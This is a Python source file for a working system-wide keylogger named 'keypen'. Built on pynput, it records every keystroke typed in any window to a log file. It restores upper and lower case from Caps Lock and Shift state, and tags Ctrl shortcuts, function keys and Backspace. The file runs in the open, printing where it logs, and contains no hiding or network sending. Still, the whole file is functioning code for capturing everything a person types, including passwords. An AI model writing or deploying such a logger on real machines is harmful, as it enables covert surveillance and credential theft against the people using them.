import re
import sys
import time
from pathlib import Path
from pynput.keyboard import Key, KeyCode, Listener

_active_listener: Listener | None = None
_active_log_path: Path | None = None

_NUMPAD_OP_MAP = {
    106: "*",
    107: "+",
    108: ",",
    109: "-",
    110: ".",
    111: "/",
}
_VK_TOKEN_RE = re.compile(r"^<(\d+)>$")


def _vk_to_char(vk: int | None, char: str | None) -> str | None:
    """Map KeyCode virtual-key numpad codes to printable characters."""
    if char:
        return char
    if vk is None:
        return None
    if 96 <= vk <= 105:
        return str(vk - 96)
    return _NUMPAD_OP_MAP.get(vk)


def _get_windows_lock_states() -> tuple[bool, bool]:
    """Return (caps_lock_on, shift_down) using Win32 GetKeyState on Windows."""
    if sys.platform == "win32":
        try:
            import ctypes

            user32 = ctypes.windll.user32
            caps_on = bool(user32.GetKeyState(0x14) & 1)  # VK_CAPITAL toggle bit
            shift_on = bool(user32.GetKeyState(0x10) & 0x8000)  # VK_SHIFT high bit
            return caps_on, shift_on
        except Exception:
            return False, False
    return False, False


def start_keypen_listener(log_path: Path | str = "log.txt") -> Listener:
    """Start a pynput keyboard listener that appends keystrokes to log_path."""
    global _active_listener, _active_log_path

    target = Path(log_path)
    resolved_target = target.resolve()
    if _active_listener is not None and getattr(_active_listener, "running", False):
        if _active_log_path == resolved_target:
            return _active_listener
        stop_fn = getattr(_active_listener, "stop", None)
        if callable(stop_fn):
            stop_fn()
        _active_listener = None
        _active_log_path = None

    target.parent.mkdir(parents=True, exist_ok=True)
    target.touch(exist_ok=True)  # exists immediately at startup

    held_ctrls: set = set()  # tracks held Ctrl keys idempotently (Ctrl_L / Ctrl_R)
    held_shifts: set = set()  # tracks held Shift keys (for Ctrl+Shift+Z Redo)
    last_printable: str | None = None
    last_printable_time = 0.0

    # Windows reports Ctrl+A..Z as ASCII control chars; Linux/macOS may report the letter.
    # Excludes \x08 (Backspace), \x09 (Tab), \x0a (LF), and \x0d (CR).
    CTRL_CHAR_MAP = {
        "\x01": "A", "\x02": "B", "\x03": "C", "\x04": "D", "\x05": "E",
        "\x06": "F", "\x07": "G", "\x0b": "K", "\x0c": "L", "\x0e": "N",
        "\x0f": "O", "\x10": "P", "\x11": "Q", "\x12": "R", "\x13": "S",
        "\x14": "T", "\x15": "U", "\x16": "V", "\x17": "W", "\x18": "X",
        "\x19": "Y", "\x1a": "Z",
    }

    def _append(text: str, is_special: bool = False) -> None:
        with target.open("a", encoding="utf-8") as f:
            if is_special:
                f.write(f" {text} ")
            else:
                f.write(text)

    def _append_printable(text: str) -> None:
        nonlocal last_printable, last_printable_time
        now = time.monotonic()
        if text == last_printable and (now - last_printable_time) < 0.025:
            return
        last_printable = text
        last_printable_time = now
        _append(text)

    def write_to_file(key):
        nonlocal last_printable

        if key in (Key.ctrl_l, Key.ctrl_r):
            held_ctrls.add(key)
            return

        if key in (Key.shift, Key.shift_l, Key.shift_r):
            held_shifts.add(key)
            return

        if held_ctrls and isinstance(key, KeyCode):
            char = key.char or ""
            ctrl_letter: str | None = None
            if char in CTRL_CHAR_MAP:
                ctrl_letter = CTRL_CHAR_MAP[char]
            elif char.lower() in ("c", "v", "x"):
                ctrl_letter = char.upper()
            elif not char:
                vk = getattr(key, "vk", None)
                if isinstance(vk, int) and 0x41 <= vk <= 0x5A:
                    ctrl_letter = chr(vk)
            if ctrl_letter is not None:
                last_printable = None
                if ctrl_letter == "Z" and held_shifts:
                    _append("[cntrl+Shift+Z]", is_special=True)
                else:
                    _append(f"[cntrl+{ctrl_letter}]", is_special=True)
                return
            if char and ord(char) < 32:
                return
            # Stale Ctrl recovery: clear stuck Ctrl state and fall through to log normally
            held_ctrls.clear()

        if isinstance(key, KeyCode) and not key.char:
            mapped = _vk_to_char(getattr(key, "vk", None), key.char)
            if mapped is not None:
                _append_printable(mapped)
                return

        letter = str(key).replace("'", "")

        vk_match = _VK_TOKEN_RE.match(letter)
        if vk_match:
            mapped = _vk_to_char(int(vk_match.group(1)), None)
            if mapped is not None:
                _append_printable(mapped)
                return

        # Function keys F1-F12 -> [fn+F1] ... [fn+F12]
        if letter.startswith("Key.f") and letter[5:].isdigit():
            n = int(letter[5:])
            if 1 <= n <= 12:
                last_printable = None
                _append(f"[fn+F{n}]", is_special=True)
                return

        if letter == "Key.space":
            last_printable = None
            _append(" ")
            return
        if letter == "Key.backspace":
            last_printable = None
            _append("[BACKSPACE]", is_special=True)
            return
        if letter == "Key.enter":
            last_printable = None
            _append("\n")
            return
        if letter in (
            "Key.shift",
            "Key.shift_l",
            "Key.shift_r",
            "Key.caps_lock",
        ):
            return

        # Other special Key.* names -> spaced bracket token (no repeat guard)
        if letter.startswith("Key."):
            last_printable = None
            _append(f"[{letter[4:].upper()}]", is_special=True)
            return

        if len(letter) == 1 and "a" <= letter.lower() <= "z":
            caps_on, win_shift = _get_windows_lock_states()
            shift_on = bool(held_shifts) or win_shift
            if caps_on or shift_on:
                letter = letter.upper() if (caps_on ^ shift_on) else letter.lower()

        _append_printable(letter)

    def on_release(key):
        if key in (Key.ctrl_l, Key.ctrl_r):
            held_ctrls.discard(key)
        elif key in (Key.shift, Key.shift_l, Key.shift_r):
            held_shifts.discard(key)

    listener = Listener(on_press=write_to_file, on_release=on_release)
    listener.start()
    _active_listener = listener
    _active_log_path = resolved_target
    return listener


if __name__ == "__main__":
    import sys

    log_path = Path(sys.argv[1]) if len(sys.argv) > 1 else Path("log.txt")
    print(f"Logging to: {log_path.resolve()}")
    print("Type in ANOTHER window to test Ctrl+C and F1-F12. Ctrl+C here stops.\n")

    _listener = start_keypen_listener(log_path)
    try:
        _listener.join()
    except KeyboardInterrupt:
        _listener.stop()
        print("Stopped.")